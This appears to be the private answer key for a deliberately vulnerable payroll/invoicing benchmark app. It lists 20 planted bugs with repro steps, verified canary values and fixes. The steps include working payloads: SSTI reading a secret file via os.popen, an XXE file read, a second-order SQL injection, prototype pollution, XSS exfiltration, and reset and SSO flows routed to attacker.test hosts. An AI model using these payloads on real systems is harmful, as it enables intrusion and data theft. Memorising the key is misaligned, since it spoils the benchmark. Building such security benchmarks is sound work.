# Daftar — Ground-Truth Vulnerability Catalog  (PRIVATE / ANSWER KEY)

> **Never served by the app. Never copied into any Docker image.** Enforced by
> `.dockerignore` + Part 9 image-scan check. This is the scoring source of truth.

## How finds are proven

Three proof types. The scorer trusts proof over prose.

- **DATA canary** — a unique value planted in a specific sensitive record. Submitting
  the value proves the data was exfiltrated, and *which* record/path exposed it.
  Canaries look like real data (a passport no., a note, an API key), not `FLAG{...}`.
- **ACTION canary** — a state change the tripwire sidecar observes (e.g. a payout
  committed twice, an internal host hit by the PDF renderer). Proves an action, not a read.
- **EXEC canary** — a secret readable *only* with code execution in a service
  (e.g. a file on `config-svc` / inside the worker). Proves RCE.

Canaries are **regenerated every round from `BENCHMARK_SEED`**, so a tool cannot
replay last round's values. The scorer loads the per-seed canary map from
`benchmark-private/canaries/<seed>.json` (produced by the Part 1 seed generator).

## Data classification (for impact-weighted scoring)

| Class | Examples | Weight |
|-------|----------|--------|
| public | company name, public invoice number | 1 |
| internal | employee list, job titles | 2 |
| confidential | salaries, bank cards, contracts | 4 |
| highly_sensitive | passport, PINFL/JSHSHIR, ID card, config-svc secrets | 8 |

## Difficulty tiers

- **T1** — one weakness, but hidden in a normal feature.
- **T2** — two steps / needs a leaked precondition.
- **T3** — three steps or a second-order effect.
- **T4** — four+ steps (the boss chain).

## Scored bugs (20)  — detail filled in during each build part

| ID | Class | Feature | Tier | Sev | Proof | Canary id | Status |
|----|-------|---------|------|-----|-------|-----------|--------|
| DF-01 | Broken tenant check (legacy v1 invoice fetch) | Invoices | T2 | High | DATA | CN-DF01-INVMEMO | LIVE (Part 4, proven) |
| DF-02 | Payroll export BOLA (no tenant check on run id) | Payroll export | T2 | High | DATA | CN-DF02-CARD | LIVE (proven) |
| DF-03 | GraphQL field-level authz gap | Reports | T2 | High | DATA | CN-DF03-PASSPORT | LIVE (Part 4, proven) |
| DF-04 | ORDER BY injection (allowlist bypass) | Report builder | T2 | Crit | DATA | CN-DF04-BACKUP | LIVE (Part 4, proven) |
| DF-05 | Second-order SQLi (nightly worker) | Company report | T3 | Crit | DATA | CN-DF05-BACKUP2 | LIVE (Part 6, proven) |
| DF-06 | Stored XSS -> support bot takeover | Support tickets | T2 | High | ACTION | CN-DF06-XSS | LIVE (Part 7, proven) |
| DF-07 | Reset poisoning via X-Forwarded-Host | Auth | T2 | High | ACTION | CN-DF07-RESET | LIVE (Part 7, proven) |
| DF-08 | Workspace-switch over-broad tokens | Multi-tenant | T2 | High | DATA | CN-DF08-PINFL | LIVE (proven) |
| DF-09 | Prototype pollution -> isBillingAdmin | Settings | T2 | High | ACTION | CN-DF09-PROTO | LIVE (proven) |
| DF-10 | Mass assignment of role on invite accept | Team invites | T2 | High | ACTION | CN-DF10-ROLE | LIVE (proven) |
| DF-11 | Webhook SSRF -> config-svc secret | Integrations | T3 | Crit | EXEC | CN-DF11-SSRF | LIVE (Part 6, proven) |
| DF-12 | HTML injection -> renderer internal fetch (SSRF) | Invoice PDF | T2 | High | ACTION | CN-DF12-PDF | LIVE (Part 6, proven) |
| DF-13 | XXE in employee XML import (lxml) | Bulk import | T2 | High | EXEC | CN-DF13-XXE | LIVE (Part 6, proven) |
| DF-14 | Zip-slip overwrites shared invoice template | Documents | T3 | Crit | ACTION | CN-DF14-ZIP | LIVE (vuln proven; canary emission = Part 8 tripwire) |
| DF-15 | SSTI in email template -> RCE in worker | Branding | T3 | Crit | EXEC | CN-DF15-SSTI | LIVE (Part 6, proven) |
| DF-16 | Payout double-approval race | Payroll | T2 | High | ACTION | CN-DF16-RACE | LIVE (proven) |
| DF-17 | Amount/currency trust on pay invoice | Payments | T2 | High | ACTION | CN-DF17-CURR | LIVE (proven) |
| DF-18 | SSO code extraction (redirect_uri/owner unchecked) | SSO | T3 | Crit | ACTION | CN-DF18-OAUTH | LIVE (proven) |
| DF-19 | Pre-account-takeover (email + SSO link) | Auth + SSO | T3 | High | ACTION | CN-DF19-PATO | LIVE (proven) |
| DF-20 | Boss chain: SSTI -> worker RCE -> config-svc unsafe deser -> RCE | Integrations | T4 | Crit | EXEC | CN-DF20-BOSS | LIVE (proven) |

## Low breadcrumbs (unscored; recon aids)

| ID | What | Feeds |
|----|------|-------|
| DF-L1 | Source maps expose SPA internals / legacy /api/v1 routes (sourcemaps enabled in web build, Part 3; v1 route arrives Part 4) | DF-01 |
| DF-L2 | Stale OpenAPI file lists deprecated endpoints (GET /api/v1/openapi.json, lists /api/v1/invoices/{number}) — LIVE | DF-01 |
| DF-L3 | Verbose upstream error leaks internal hostname `config-svc` (GET /api/v2/integrations/providers → 502 echoes `upstream: http://config-svc:8000/internal/config`) — LIVE | DF-11, DF-20 |
| DF-L4 | Invite token leaks via Referer to analytics stub | DF-10 |
| DF-L5 | Signup timing user enumeration | DF-07, DF-19 |

## Decoys (safe; measure false positives)

| ID | Looks like | Why it's actually safe |
|----|-----------|------------------------|
| DC-1 | `?file=` download | id maps through a strict allowlist |
| DC-2 | Sequential invoice numbers | authorization enforced per tenant |
| DC-3 | `?next=` open redirect | strict host allowlist |
| DC-4 | SQL-looking validation errors | no query involved |
| DC-5 | SVG upload | served from sandbox origin, CSP + attachment disposition |
| DC-6 | "Test webhook" button | pinned resolved IP, no redirects |
| DC-7 | JWT with visible alg header | strict alg + signature verification |
| DC-8 | Raw HTML in markdown | sanitized correctly |
| DC-9 | `/admin` route | real role check |

## Per-bug detail template (filled per part)

```
### DF-NN — <title>
- File(s):
- Class / Tier / Severity:
- Precondition(s):
- Repro (steps):
- Proof: <canary id> in <record/path> | tripwire event <name>
- Why it is hard (why a scanner/template misses it):
- Real-world fix:
```

## Implemented bug detail

### DF-03 — GraphQL field-level authorization gap
- File: `services/api/src/graphql.ts`
- Class / Tier / Severity: Broken object/field authz / T2 / High
- Precondition: authenticated (any self-signup account); knowledge of a target
  employee UUID from another tenant (leak via DF-04 or other recon).
- Repro: `POST /api/v2/graphql` with `{ employee(id:"<co01 emp id>") { passport pinfl manager { passport } } }`.
  `employees` is tenant-scoped (safe); `employee(id)` is NOT — no company_id filter
  — and `passport`/`pinfl` are returned to any role.
- Proof: CN-DF03-PASSPORT (co01 employee passport_number) — verified: extracted
  `CA0347776` cross-tenant.
- Why hard: the list query looks correctly scoped; the gap is only on the by-id
  resolver + the per-field exposure. GraphQL hides it from REST-oriented scanners;
  it needs an id obtained elsewhere (a chain), so single-request tools miss it.
- Fix: enforce tenant scope in `employee(id)` (`where company_id = ctx.cid`), and
  gate `passport`/`pinfl` behind a role check (owner/admin/accountant).

### DF-08 — over-broad workspace-switch token (cross-tenant HR)
- Files: `services/api/src/workspaces.ts` (`POST /api/v2/workspaces/switch`, the
  bug), `services/api/src/features.ts` (`GET /api/v2/employees/:id`, the payoff —
  correctly scoped on its own).
- Class / Tier / Severity: broken multi-tenant authz / T2 / High; DATA.
- Precondition: any authenticated account — including a brand-new one from
  self-signup (caller is owner of their own fresh workspace). Workspace slugs are
  enumerable (co01, co02, …; they also match login email domains `@coNN.example`).
- Repro:
  1. `POST /api/v2/auth/signup` → owner token for your own workspace.
  2. `POST /api/v2/workspaces/switch {"slug":"co01"}` → a valid token with
     `cid=<tenant_a>` and `role=owner`. The switch verifies NO membership in the
     target and carries the caller's origin role across — over-broad token.
  3. `GET /api/v2/employees/:id` (the full-HR detail) now returns tenant_a's
     employee record incl. `pinfl` / `passport_number` / `bank_card` / `iban`.
- Proof: CN-DF08-PINFL (tenant_a employee[5] `pinfl`) — verified end-to-end:
  control fetch with the origin token 404s (endpoint is properly scoped), then
  after the switch the same fetch returns `pinfl=31210701552955` (and
  `passport=CA0347776`, same employee as DF-03).
- Why hard: the data endpoint is correctly tenant-scoped, so a scanner probing it
  directly sees nothing; the flaw is that `session.cid` is attacker-controllable
  via an unrelated token-minting endpoint. Exploiting it is a two-step chain
  (switch → read) and needs a target workspace slug from recon.
- Fix: in the switch, look up `memberships.find(sub, targetCompany)`; 403 if
  absent, and set `role` from THAT membership, never from the origin session.
- Distinct from DF-03: DF-03 is a GraphQL by-id resolver missing its tenant
  filter (field-authz gap); DF-08 is a forged active-workspace claim against
  correctly-scoped REST. Same victim record, two independent root causes.

### DF-10 — mass assignment of role on invite accept
- File: `services/api/src/invites.ts` (`POST /api/v2/invites`,
  `POST /api/v2/invites/accept`).
- Class / Tier / Severity: mass assignment -> privilege escalation / T2 / High;
  ACTION.
- Precondition: a valid invite token. A fresh self-signup is `owner`, so it can
  mint invites in its own workspace and demonstrate the primitive; the real-world
  impact is an invitee onboarded at a low role self-promoting.
- Repro:
  1. `POST /api/v2/invites {"email":"x@…","role":"employee"}` → invite token.
  2. `POST /api/v2/invites/accept {"token":…,"fullName":…,"password":…,"role":"owner"}`.
     The accept uses `body.role ?? invite.role`, so the invitee's injected role
     wins; the created user + membership become `owner`.
- Proof: CN-DF10-ROLE = `DFTR-INVITE-...` (seed-derived; emitted when the accepted
  role outranks the invited one). Verified: control accept (no role field) →
  `employee`, no grant; injected `role:"owner"` → `owner` +
  `DFTR-INVITE-DD6E3D404A771D28`.
- Why hard: the obvious path (accept as invited) is benign; the escalation only
  appears when the client adds a field the schema quietly tolerates — a classic
  mass-assignment that a happy-path scanner never sends.
- Fix: never read `role` from the accept body — the invited role in the token is
  authoritative; validate the accept body against an explicit allowlist of fields.

### DF-02 — payroll export BOLA (no tenant/ownership check on run id)
- Files: `services/api/src/payroll.ts` (`GET /api/v2/payroll/runs/:id/export`, the
  bug; `GET /api/v2/payroll/runs` is the correctly-scoped discovery surface).
- Class / Tier / Severity: broken object-level authz / T2 / High; DATA.
- Precondition: any authenticated account + a target run id (co01 run id via
  DF-08's run list, or other recon).
- Repro: `GET /api/v2/payroll/runs/:id/export` looks the run up by id ALONE (no
  `company_id = session.cid`), returning its items — each employee's bank card,
  gross and net pay. Verified: exported a tenant_a run with a fresh attacker's
  OWN-workspace token (proving the export, not the session, is broken) →
  CN-DF02-CARD `9999913150925707`.
- Why hard: the run LIST is correctly scoped, so the obvious endpoint looks safe;
  the export is a separate route whose tenant filter is missing, and it needs a
  foreign run id from a prior step (chain with DF-08).
- Fix: `.andWhere({ company_id: session.cid })` on the export, and gate by role
  (owner/admin/accountant), never return it to a plain employee or outsider.

### DF-09 — prototype pollution -> billing-admin escalation
- File: `services/api/src/billing.ts` (`PUT /api/v2/billing/profile` merge-patch,
  `GET /api/v2/billing/admin/ledger` gate).
- Class / Tier / Severity: prototype pollution -> privilege escalation / T2 / High;
  ACTION.
- Precondition: any authenticated account.
- Repro:
  1. `PUT /api/v2/billing/profile` with `Content-Type: application/merge-patch+json`
     and body `{"__proto__":{"isBillingAdmin":true}}`. That content type is parsed
     with plain `JSON.parse` (bypassing Fastify's secure-json-parse), so the own
     `__proto__` key survives and the naive recursive merge writes
     `isBillingAdmin` onto `Object.prototype`.
  2. `GET /api/v2/billing/admin/ledger` builds a fresh `{}` and checks
     `opts.isBillingAdmin` — now inherited `true` — and returns the grant.
- Proof: CN-DF09-PROTO = `DFTR-BILLING-...` (seed-derived; api TS mirror matches
  the canary map). Verified: ledger 403 before, returns
  `DFTR-BILLING-6B1AB2BBF41AC675` after the patch.
- Why hard: needs the right content type to defeat the framework's built-in
  proto-pollution guard, and the sink (the ledger) is a different endpoint from
  the pollution source — a two-request, stateful exploit.
- Fix: never apply user input with an unguarded recursive merge; reject
  `__proto__`/`constructor`/`prototype` keys (or use Maps / null-proto objects);
  keep the secure JSON parser for ALL content types; derive admin rights from the
  session/membership, not an ambient object flag.
- NOTE: pollution persists for the api process until restart — the benchmark
  reset (Part 9) restarts the api between rounds.

### DF-16 — payout double-approval race (check-then-act, no lock)
- File: `services/api/src/payroll.ts` (`POST /api/v2/payroll/payouts/:id/approve`).
- Class / Tier / Severity: TOCTOU race condition / T2 / High; ACTION.
- Precondition: any authenticated account (approve a payout in your own workspace;
  the bug is the race, not cross-tenant).
- Repro: create a pending payout, then fire many concurrent approvals. Each reads
  `status==='pending'`, awaits the (simulated) gateway call, then inserts an
  approval row and flips the status — with no lock and no atomic conditional
  update, so all concurrent calls pass the guard and settle. A payout approved
  more than once returns the double-spend token.
- Proof: CN-DF16-RACE = `DFTR-PAYOUT-...` (seed-derived). Verified: 12 concurrent
  approvals → payout approved 12×, `double_spend_token=DFTR-PAYOUT-45574CCD7D725744`
  (sequentially the 2nd approval 409s).
- Why hard: invisible to a single-request scanner; only concurrency exposes it,
  and the window is realistic (a gateway round-trip).
- Fix: atomic guarded update (`UPDATE payouts SET status='approved' WHERE id=? AND
  status='pending'` and act only if a row changed), a row lock
  (`SELECT … FOR UPDATE`), or an idempotency key / unique constraint on
  (payout_id) in payout_approvals.

### DF-04 — ORDER BY injection via allowlist bypass (JSON array path)
- File: `services/api/src/features.ts` (`POST /api/v2/reports/query`)
- Class / Tier / Severity: SQL injection / T2 / Critical
- Precondition: authenticated (any self-signup account).
- Repro: the string `order` path is allowlisted (safe); the multi-column array
  path `order:[{col,dir}]` is concatenated into `orderByRaw` unvalidated. Error-based
  boolean oracle extracts arbitrary columns cross-tenant via a correlated subquery.
- IMPORTANT exploitation note: Postgres **constant-folds `1/0` at plan time** when
  the CASE can be simplified, so a naive `CASE WHEN <pred> THEN 1 ELSE 1/0 END`
  errors regardless of truth. Working oracle wraps the zero in a subquery:
  `1/(SELECT CASE WHEN <pred> THEN 1 ELSE 0 END)`.
- Proof: CN-DF04-BACKUP — verified: extracted `UZ-REC-9E52CCA8EB8C` (co01 owner
  hidden `backup_code`, a column the REST API never returns).
- Why hard: the obvious string sort path is safe and even returns a SQL-looking
  error (decoy DC-4), steering testers away; only the newer array shape is
  injectable, and extraction needs the non-obvious subquery-wrapped oracle.
- Fix: validate every `{col}` against the same allowlist on the array path; never
  build ORDER BY from raw input.

### DF-01 — broken tenant check on legacy v1 invoice fetch
- File: `services/api/src/legacy.ts` (`GET /api/v1/invoices/:number`)
- Class / Tier / Severity: Broken access control (IDOR) / T2 / High
- Precondition: authenticated (any self-signup account).
- Repro: v2 `GET /api/v2/invoices/:id` is tenant-scoped (404 cross-tenant). The
  legacy v1 route fetches by sequential invoice NUMBER with no company_id filter.
  Enumerate `INV-2026-#####` to read other tenants' invoices incl `private_memo`.
- Breadcrumbs: DF-L1 (sourcemaps) + DF-L2 (`/api/v1/openapi.json`) point at v1.
- Proof: CN-DF01-INVMEMO — verified: `GET /api/v1/invoices/INV-2026-00020` leaked
  memo containing token `96144407` from a tenant the attacker is not a member of.
- Why hard: v2 is correctly scoped, so the vuln is invisible unless the tester
  discovers the deprecated v1 surface (recon chain) and switches id->number.
- Fix: retire v1, or add the same `company_id = session.cid` check; look invoices
  up by id, not guessable number.

### DF-11 — webhook SSRF reaching config-svc (worker-side guard gap)
- Files: `services/api/src/integrations.ts` (enqueue), `services/worker/app.py`
  (`_webhook_test` / `_is_blocked`), `services/config-svc/app.py` (target).
- Class / Tier / Severity: SSRF / T3 / Critical.
- Precondition: authenticated (any self-signup account); knowledge of the
  internal hostname `config-svc` (recon via DF-L3 — LIVE: `GET
  /api/v2/integrations/providers` returns 502 with
  `upstream: http://config-svc:8000/internal/config`, handing the attacker the
  exact SSRF target. The api's own direct fetch fails because it has no
  internalnet route — same isolation that makes the worker the only sink.).
- Repro: `POST /api/v2/integrations/webhooks/test {"url":"http://config-svc:8000/internal/config"}`,
  then `GET /api/v2/integrations/webhooks/test/{id}`. The webhook is delivered by
  the WORKER (on internalnet); its guard blocks 127/10/192.168/169.254 but
  **omits 172.16/12** (Docker's range), so the internal host resolves + is fetched
  and its body is reflected back.
- Proof: CN-DF11-SSRF — verified: leaked `api_key` DFTR-CONFIG-... from config-svc,
  a host with no route from the proxy.
- Why hard: api itself can't reach internalnet (so a naive SSRF test from the api
  fails and looks safe); the reachable sink is the async worker, and the guard is
  *almost* right — only the Docker range is missing. The sync verifier (DC-6)
  blocks correctly, misdirecting testers.
- Fix: block 172.16/12 (and all RFC-1918 + link-local + ULA); re-validate after
  DNS resolution and after every redirect; prefer an egress allowlist.

### DF-05 — second-order SQL injection in the worker's report builder
- Files: `services/api/src/routes.ts` (signup stores company name, parameterized),
  `services/api/src/features.ts` (`POST /api/v2/reports/company/rebuild` enqueues,
  `GET /api/v2/reports/company` reads), `services/worker/app.py` (`_report_build`
  — the sink).
- Class / Tier / Severity: Second-order SQLi / T3 / Critical.
- Precondition: authenticated (any self-signup account). The attacker controls
  their own company name and can rebuild + read their own report.
- Repro:
  1. Sign up with `companyName` = `D'||(SELECT string_agg(backup_code,chr(10)) FROM users)||'`
     (stored verbatim via a parameterized INSERT — no error, looks safe).
  2. `POST /api/v2/reports/company/rebuild` (enqueues a worker job).
  3. `GET /api/v2/reports/company` — the `summary` field now contains every
     user's `backup_code`, cross-tenant.
- Proof: CN-DF05-BACKUP2 — verified: the summary dumped 574 cross-tenant
  `backup_code`s including `UZ-REC-9E52CCA8EB8C` (tenant_a owner; same value as
  DF-04, reached by a completely different path). `backup_code` is never returned
  by any API, so its presence proves injection, not scraping.
- Why hard: the input enters through the api (TypeScript/Knex) parameterized, so
  a scanner fuzzing signup sees no error and no reflected injection. The sink is
  a *different service* (Python/psycopg2), runs *asynchronously* in a batch job
  the attacker never calls directly, and the result surfaces at a *third*
  endpoint. The worker author trusted the name because "it's already in our DB."
  Payload uses `||` concatenation (valid, silent) — no error oracle.
- Fix: parameterize the summary INSERT (bind the name); never concatenate stored
  values into SQL on the assumption that persisted data is trusted.

### DF-13 — XXE in the employee XML import (doc-service / lxml)
- Files: `services/api/src/documents.ts` (`POST /api/v2/employees/import` forwards
  raw XML), `services/doc-service/app.py` (`/parse/employees`, the vulnerable
  `etree.XMLParser(resolve_entities=True, no_network=False, load_dtd=True)`).
- Class / Tier / Severity: XXE / T2 / High (EXEC proof).
- Precondition: authenticated (any self-signup account).
- Repro: `POST /api/v2/employees/import` (content-type application/xml) with
  `<!DOCTYPE employees [ <!ENTITY xxe SYSTEM "file:///app/secrets/service.key"> ]>`
  and `<name>&xxe;</name>`. The returned preview's `name` is the file contents.
- Proof: CN-DF13-XXE — verified: leaked `DFTR-DOC-BF7EEBBFBD6552E3` (the
  doc-service's seed-derived secret file), reflected as an employee name.
- Why hard: the api is clean — it only forwards bytes to an internal service a
  tester cannot see; the vulnerable parser lives in a *different* service
  (Python/lxml) off the public path. 1C-style XML import is a genuinely common
  Uzbek/CIS accounting feature, so the attack surface looks like a normal
  feature, not a probe target. Also reachable for blind SSRF (entity → internal
  URL) toward config-svc/idp.
- Fix: use `defusedxml` or an lxml parser with `resolve_entities=False`,
  `no_network=True`, `load_dtd=False`; reject DOCTYPE entirely for imports.

### DF-15 — SSTI -> RCE in the worker (email-template preview)
- Files: `services/api/src/settings.ts` (PUT stores template parameterized; POST
  enqueues `template_preview`; GET reads result), `services/worker/app.py`
  (`_template_preview` → `jinja2.Template(tpl).render(...)`, unsandboxed).
- Class / Tier / Severity: SSTI -> RCE / T3 / Critical (EXEC proof).
- Precondition: authenticated (any self-signup account), setting its own
  company's email template.
- Repro:
  1. `PUT /api/v2/settings/email-template` `{"template":"{{ cycler.__init__.__globals__.__builtins__.__import__('os').popen('cat /app/secrets/worker.key').read() }}"}`
  2. `POST /api/v2/settings/email-template/preview` → `GET …/preview/{id}`.
  3. The `rendered` field is the command output. `{{ 7*7 }}` → `49` is the tell.
- Proof: CN-DF15-SSTI — verified: RCE read `/app/secrets/worker.key` =
  `DFTR-WORKER-803E38182BD7F6A9`.
- Why hard: input is stored parameterized by the api (TS/Knex) — no error at
  write time; the sink is the worker (Python/Jinja2), async, off the public path.
  Second-order, like DF-05. The feature (custom branded emails) is ordinary.
- Impact / pivot: arbitrary code execution on the WORKER, which is on
  internalnet — the foothold for the DF-20 boss chain (worker → Redis/gopher →
  deserialization) and for reaching config-svc/pay-gateway/idp directly.
- Fix: render with a sandboxed environment (`SandboxedEnvironment`) AND treat
  templates as data (allow only a fixed placeholder set / logic-less engine); do
  not compile tenant-supplied Jinja with the default environment.

### DF-12 — invoice renderer SSRF (server-side resource fetch)
- Files: `services/api/src/features.ts` (`POST /api/v2/invoices` create,
  `POST /api/v2/invoices/:id/render`), `services/doc-service/app.py`
  (`/render/invoice` + `_inline_resources`, which fetches every `src` URL).
- Class / Tier / Severity: SSRF / T2 / High (ACTION proof).
- Precondition: authenticated (any self-signup account).
- Repro:
  1. `POST /api/v2/invoices` with a line item whose `description` is
     `<img src="http://config-svc:8000/internal/config">`.
  2. `POST /api/v2/invoices/:id/render`. The renderer resolves the URL
     server-side and embeds the body in the returned HTML.
- Proof: CN-DF12-PDF — verified: leaked config-svc `db_password`
  `DFTR-CONFIG-2F364473142FB033` (deliberately a DIFFERENT field than DF-11's
  `api_key`, reached by a DIFFERENT sink).
- Why hard: this is a *second* SSRF path, distinct from DF-11 — the sink is the
  HTML renderer resolving resources (exactly how wkhtmltopdf / weasyprint behave),
  not an obvious "fetch this URL" endpoint. Line-item descriptions are not an
  obvious injection surface, and the fetch happens inside an internal service.
- Fix: never resolve remote resources during server-side render, or restrict to
  an allowlist of asset hosts; escape/strip markup from line-item fields.

### DF-14 — zip-slip in bulk document import (overwrites shared template)
- Files: `services/api/src/documents.ts` (`POST /api/v2/documents/bulk`,
  zip buffer forwarded verbatim), `services/doc-service/app.py`
  (`/import/bulk` — extracts with `os.path.join(dest, name)` and no containment).
- Class / Tier / Severity: path traversal (zip-slip) / T3 / Crit (ACTION proof).
- Precondition: authenticated (any self-signup account).
- Repro:
  1. Build a zip containing a member named `../../templates/invoice.html` whose
     body is an attacker-controlled template (keeping `__COMPANY__`/`__NUMBER__`/
     `__ROWS__` so renders still succeed).
  2. `POST /api/v2/documents/bulk` with that zip (`content-type: application/zip`).
     Extraction target is `/app/data/<cid>/`; the `../../` member resolves to the
     SHARED `/app/templates/invoice.html` and overwrites it.
  3. Any tenant's subsequent `POST /api/v2/invoices/:id/render` now renders
     through the poisoned template → cross-tenant render injection.
- Proof: CN-DF14-ZIP — **vuln mechanically proven**: attacker tenant A's upload
  overwrote the template; a DIFFERENT tenant B's render returned the attacker's
  injected sentinel. Because this is a WRITE primitive (no secret to exfiltrate),
  the canary is a **tripwire** value `service_secret(seed,'doc-service',
  'template_tripwire')`, emitted by the Part 8 sidecar when the template hash
  departs from its seeded baseline (status `pending_tripwire`).
- Why hard: the import endpoint looks like a mundane "upload scanned docs"
  feature; the dangerous `../` member is invisible to anyone who only reads the
  file listing, and the impact is **second-order and cross-tenant** — it detonates
  in a victim's render, not the attacker's request. Chains naturally into DF-12.
- Fix: resolve each member to an absolute path and reject any that escapes the
  tenant dir (`os.path.realpath(target).startswith(realpath(dest))`); never let
  user uploads write into a shared template directory.

### DF-06 — stored XSS -> support-bot takeover (support tickets)
- Files: `services/api/src/support.ts` (ticket CRUD, the staff-only
  `GET /api/v2/support/directory`, the shared-secret `_bootstrap` mint, and the
  vulnerable `GET /support/console` page), `services/api/src/auth.ts`
  (`support` role + `support_session` cookie fallback for `@fastify/jwt`),
  `bots/support-agent/app.py` (the victim: a real headless Chromium that opens
  the console every 15s).
- Class / Tier / Severity: stored XSS / T2 / High (ACTION proof).
- Precondition: authenticated (any self-signup account).
- Repro (black-box, through the proxy):
  1. File a *receiver* ticket A: `POST /api/v2/support/tickets` — note its id.
  2. File a *carrier* ticket B whose `body` is an `<img src=x onerror="…">`
     payload (innerHTML does NOT run `<script>`, so the vector is an event
     handler). The handler does, in the agent's cookie session:
     `fetch('/api/v2/support/directory',{credentials:'include'})` then
     `POST /api/v2/support/tickets/<A>/reply` with the stolen `escalation_code`.
  3. The support agent opens `/support/console`, which renders every open
     ticket's `body` with `innerHTML`; B detonates in the agent's session.
  4. `GET /api/v2/support/tickets/<A>` — a `staff`-authored reply now carries
     the code.
- Proof: CN-DF06-XSS — verified end-to-end: a tenant `owner` gets 403 on
  `/support/directory`, but the bot-side XSS exfiltrated `DFTR-SUPPORT-7F0CC14EC65228FA`
  into the attacker's thread ~15s after filing (agent poll interval).
- Why hard: the injection detonates in a *different* actor's authenticated
  browser, asynchronously, off the public request/response path — a single-shot
  scanner that only inspects its own responses sees nothing reflected. The
  privileged prize (`/support/directory`) is 403 to the attacker directly; it is
  only reachable *through* the agent's ambient cookie session. The sink is
  `innerHTML`, so naive `<script>` payloads silently fail and must be replaced
  with an event-handler vector — a realism/skill filter.
- Fix: escape/sanitize ticket bodies before render (treat as text, or sanitize
  HTML with an allowlist); scope `/support/directory` tighter and never expose
  cross-tenant data to a session reachable by injected markup; set a strict CSP
  on the console; prefer a non-ambient (header-bearer) auth for staff tooling.

### DF-07 — reset-link poisoning via X-Forwarded-Host (account takeover)
- Files: `services/api/src/recovery.ts` (`/auth/reset/request` builds the link
  from `req.protocol`/`req.hostname`; `/auth/reset/confirm`; the `/me/security`
  prize reader; the `/collab` beacon), `bots/email-clicker/app.py` (the victim
  mail reader that follows links and beacons off-site clicks).
- Class / Tier / Severity: host-header injection / T2 / High (ACTION proof).
- Precondition: a known victim email (seeded accounts are enumerable; emails also
  leak via DF-01/03). Attacker needs only a self-signup session to poll the beacon.
- Repro (black-box, through the proxy):
  1. `POST /api/v2/auth/reset/request {"email":"<victim>"}` with header
     `X-Forwarded-Host: oob-...attacker.test`. nginx forwards Host verbatim and
     passes the X-Forwarded-Host through; Fastify (trustProxy) uses it as
     `req.hostname`, so the emailed link's base becomes the attacker's host.
  2. The email-clicker bot (victim's mail client) follows the link; its host is
     not the app host, so the full URL (incl the one-time `token`) is recorded
     into the in-band beacon.
  3. `GET /api/v2/collab?host=<attacker host>` returns the captured URL →
     `POST /api/v2/auth/reset/confirm {token,password}` → log in as the victim →
     `GET /api/v2/me/security` returns `security_phrase`.
- Proof: CN-DF07-RESET — verified end-to-end: beacon captured the poisoned link
  ~5s after the request; the token reset the tenant_a owner's password and the
  takeover read `UZ-SEC-8D065ABC01E6` (the victim-only recovery phrase, never
  exposed to any other session).
- Why hard: the reset response leaks nothing (202, no token), so a scanner
  inspecting its own responses sees a correct, boring flow. The token only
  escapes when a *different* actor (the victim's mail client) follows the
  poisoned link asynchronously — second-order, off the request/response path.
  The capture needs an OOB-style collector (here the in-band beacon) and the
  chain only pays off by actually taking the account over.
- Fix: build reset links from a trusted configured origin (`config.publicBaseUrl`),
  never from the request Host / X-Forwarded-Host; pin an allowlist of valid hosts
  at the proxy; bind the token to the account and invalidate on use (already) and
  on password change.

### Breadcrumb DF-L5 (signup timing enumeration) — not yet tuned
`/auth/reset/request` answers 202 uniformly (no user disclosure there), but
`/auth/signup` returns 409 `email_taken` for existing addresses, which already
enumerates users; a timing-based variant (DF-L5) can be layered later. Feeds
DF-07/DF-19 target discovery.

### DF-17 — amount/currency trust on invoice settlement
- Files: `services/api/src/features.ts` (`POST /api/v2/invoices/:id/pay` enqueues
  a charge with the caller's amount/currency unchecked; `GET /api/v2/invoices/pay/:id`
  reads the result), `services/worker/app.py` (`_charge` forwards to the gateway),
  `services/pay-gateway/app.py` (`/charge` foreign-acquirer path).
- Class / Tier / Severity: broken business logic / T2 / High (ACTION proof).
- Precondition: authenticated (any self-signup account); the attacker pays one
  of their own invoices.
- Repro:
  1. Create a UZS invoice (`POST /api/v2/invoices`).
  2. `POST /api/v2/invoices/:id/pay {"amount":1,"currency":"USD"}` — neither
     amount nor currency is validated against the invoice.
  3. `GET /api/v2/invoices/pay/:jobid` — the gateway receipt now carries
     `settlement_auth` (the FX acquirer authorisation), because a non-UZS charge
     is routed through the cross-border acquirer.
- Proof: CN-DF17-CURR — verified: the USD charge surfaced `DFTR-PAY-E5999A0B3A0DA01B`
  while the UZS control charge did not (so the value proves the currency-trust
  bug was exercised, not a normal payment).
- Why hard: the api stores/forwards without erroring; the dangerous branch is in
  a *different* internal service the tester cannot see, reached only via the
  async worker (api has no internalnet route). Underpayment (amount trust) is a
  silent logic flaw with no reflected signal; the currency path gives the only
  tangible artifact.
- Fix: validate amount == invoice.total and currency == invoice.currency
  server-side before charging; treat the gateway as untrusted and reconcile.

### DF-18 / DF-19 — SSO code extraction -> pre-account-takeover
- Files: `services/api/src/sso.ts` (`/auth/sso/start` + `/start/:id`,
  `/auth/sso/callback` + `/callback/:id`), `services/worker/app.py`
  (`_sso_authorize`, `_sso_verify`), `services/idp/app.py` (`/authorize`).
- Class / Tier / Severity: broken SSO / T3 / Crit (DF-18), High (DF-19); ACTION.
- Precondition: a known victim email; no account needed (fully pre-auth).
- Repro:
  1. `POST /api/v2/auth/sso/start {"email":"<victim>","redirect_uri":"https://evil.attacker.test/cb"}`,
     then `GET /api/v2/auth/sso/start/:id`. The api brokers the idp /authorize
     call via the worker and returns the victim's `code` (and an `authorize_url`
     aimed at the attacker's redirect_uri). It validates neither the
     redirect_uri (no allowlist) nor that the caller owns the email — **DF-18**.
  2. `POST /api/v2/auth/sso/callback {"code":"<that code>","email":"<victim>"}`,
     then `GET /api/v2/auth/sso/callback/:id` → the worker re-asks the idp for
     the email's code, it matches, and the api mints a **victim session** — no
     password, no consent — **DF-19**. `GET /api/v2/me/security` then returns the
     victim's `security_phrase`.
- Proof: CN-DF18-OAUTH (the victim's seed-derived SSO code, `sha256(seed:authcode:
  <email>)[:24]` — predictable to the scorer, proving extraction) and
  CN-DF19-PATO (the taken-over account's recovery phrase). Verified end-to-end
  against tenant_b owner `komil.sobirov.720@co02.example`.
- Why hard: the idp is internalnet-only, so the dangerous code-exchange is
  async + worker-brokered and never on the public request/response path; the
  idp is permissive by design (mints a code for any email, reflects redirect_uri)
  and the *consumption* bug lives in the api. The chain only pays off by
  obtaining a victim code (DF-18) and then consuming it (DF-19).
- Fix: register and strictly match redirect_uris; bind the SSO code to an
  authenticated authorization step (the user must actually log in at the idp);
  never treat a minted code as proof of ownership; scope provisioning to
  verified emails only.

